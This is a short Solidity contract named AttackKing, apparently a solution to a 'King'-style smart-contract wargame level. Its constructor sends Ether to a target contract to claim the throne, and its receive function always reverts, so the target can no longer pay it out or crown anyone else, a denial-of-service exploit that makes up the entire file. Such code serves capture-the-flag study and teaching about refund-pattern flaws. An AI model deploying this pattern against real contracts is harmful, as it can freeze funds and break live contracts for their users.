// SPDX-License-Identifier: MIT

pragma solidity ^0.8.0;

contract AttackKing {
    constructor(address payable targetContract) payable {
        (bool success, ) = targetContract.call{value: msg.value}("");
        require(success, "External call failed");
    }

    receive() external payable {
        revert();
    }
}
